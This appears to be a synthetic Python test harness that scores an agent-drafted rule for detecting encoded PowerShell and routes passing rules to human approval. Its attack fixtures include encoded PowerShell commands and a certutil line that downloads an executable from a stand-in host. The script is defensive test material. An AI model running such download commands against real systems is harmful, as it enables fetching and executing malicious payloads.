"""Promotion gate for an agent-drafted rule (synthetic, seed 11)."""
import random, re
random.seed(11)
CAND = re.compile(r"powershell.*-enc\S*\s+[A-Za-z0-9+/=]{40,}", re.I)
benign = [f"powershell -File backup_{i}.ps1" for i in range(4000)]
benign += [f"powershell -enc {'A'*60}" for _ in range(12)]  # admin
rnd = lambda: "".join(random.choices("ABCDEFGH", k=80))
attack = [f"powershell -nop -enc {rnd()}" for _ in range(45)]
attack += [f"cmd /c certutil -urlcache -f http://x/{i}.exe"
           for i in range(15)]                  # not covered
tp = sum(bool(CAND.search(e)) for e in attack)
fp = sum(bool(CAND.search(e)) for e in benign)
recall, fp10k = tp / len(attack), fp / len(benign) * 10_000
GATE = {"min_recall": 0.60, "max_fp_per_10k": 25}
ok = (recall >= GATE["min_recall"]
      and fp10k <= GATE["max_fp_per_10k"])
print(f"replay: {len(attack)} attack, {len(benign)} benign")
print(f"recall={recall:.2f} fp_per_10k={fp10k:.1f}")
print(f"limits: {GATE}")
print("decision:", "SHADOW (human approves)" if ok else "REJECT")
